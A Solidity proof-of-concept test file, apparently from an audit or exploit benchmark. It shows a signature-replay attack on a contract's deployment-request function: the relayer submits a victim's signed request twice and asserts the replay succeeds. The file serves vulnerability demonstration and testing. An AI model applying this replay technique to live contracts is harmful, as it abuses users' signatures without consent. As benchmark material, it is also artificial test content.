// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);
        _attacker(relayer);
        _victim(victim);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64ProposalData";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First submission by relayer (legitimate use of victim's signature)
        vm.prank(relayer);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, serverURL, sig);

        // Replay the same victim signature
        vm.prank(relayer);
        bool ok = true;
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, serverURL, sig) {
            // replay succeeded
        } catch {
            ok = false;
        }
        assertTrue(ok, "replay should succeed if vuln exists");
    }
}
